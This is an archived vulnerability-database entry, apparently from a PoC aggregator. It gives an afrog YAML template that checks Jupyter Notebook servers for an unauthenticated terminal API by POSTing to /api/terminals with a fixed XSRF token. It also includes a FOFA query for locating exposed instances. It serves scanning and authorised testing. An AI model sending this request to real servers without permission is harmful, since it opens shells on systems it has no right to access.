---
title: 'jupyter-notebook-rce: Jupyter Notebook RCE'
cve: ''
severity: 高危
type: ''
vendor: jupyter
product: jupyter notebook
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jupyter-notebook-rce.yaml
biupoc_url: https://poc.biu.life/ti/KY6YfqkcYyQ4L4hpYNSMkrtmBppDMKMBG-Gxx6jm0i0TMfQduMcuST1P2QiW_B55Zs5EKmRJwwA
references:
- https://github.com/vulhub/vulhub/blob/master/jupyter/notebook-rce/README.md
- https://blog.jupyter.org/cve-2021-32797-and-cve-2021-32798-remote-code-execution-in-jupyterlab-and-jupyter-notebook-a70fae0d3239
- https://github.com/google/security-research/security/advisories/GHSA-c469-p3jp-2vhx
- https://blog.doyensec.com/2022/10/27/jupytervscode.html
- https://blog.s1r1us.ninja/research/cookie-tossing-to-rce-on-google-cloud-jupyter-notebooks
- https://nvd.nist.gov/vuln/detail/CVE-2021-32797
- https://www.imperva.com/blog/code-execution-in-jupyter-notebook-exports/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/jupyter-notebook-rce.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/jupyter_notebook_rce/
---

# jupyter-notebook-rce: Jupyter Notebook RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KY6YfqkcYyQ4L4hpYNSMkrtmBppDMKMBG-Gxx6jm0i0TMfQduMcuST1P2QiW_B55Zs5EKmRJwwA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jupyter notebook
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="Jupyter-Notebook"

## PoC

```yaml
id: jupyter-notebook-rce

info: 
  name: Jupyter Notebook RCE
  author: xpoc
  severity: critical
  verified: true
  description: |
    FOFA: app="Jupyter-Notebook"
  tags: jupyter,rce
  created: 2023/06/22

rules:
  r1:
    request:
      method: POST
      path: /api/terminals
      headers:
        X-XSRFToken: 2|7a4faae0|819f5adf7edaef5e74502c9d0c75a604|1653492335
        cookie: _xsrf=2|7a4faae0|819f5adf7edaef5e74502c9d0c75a604|1653492335
    expression: |
      response.status == 200 && 
      response.body.bcontains(b"name") && 
      response.body.bcontains(b"last_activity")
expression: r1()
```

独立文件：[`pocs/2025/2025_jupyter-notebook-rce-jupyter-notebook-rce.yaml`](../../pocs/2025/2025_jupyter-notebook-rce-jupyter-notebook-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jupyter-notebook-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/jupyter/notebook-rce/README.md
- https://blog.jupyter.org/cve-2021-32797-and-cve-2021-32798-remote-code-execution-in-jupyterlab-and-jupyter-notebook-a70fae0d3239
- https://github.com/google/security-research/security/advisories/GHSA-c469-p3jp-2vhx
- https://blog.doyensec.com/2022/10/27/jupytervscode.html
- https://blog.s1r1us.ninja/research/cookie-tossing-to-rce-on-google-cloud-jupyter-notebooks
- https://nvd.nist.gov/vuln/detail/CVE-2021-32797
- https://www.imperva.com/blog/code-execution-in-jupyter-notebook-exports/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/jupyter-notebook-rce.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/jupyter_notebook_rce/
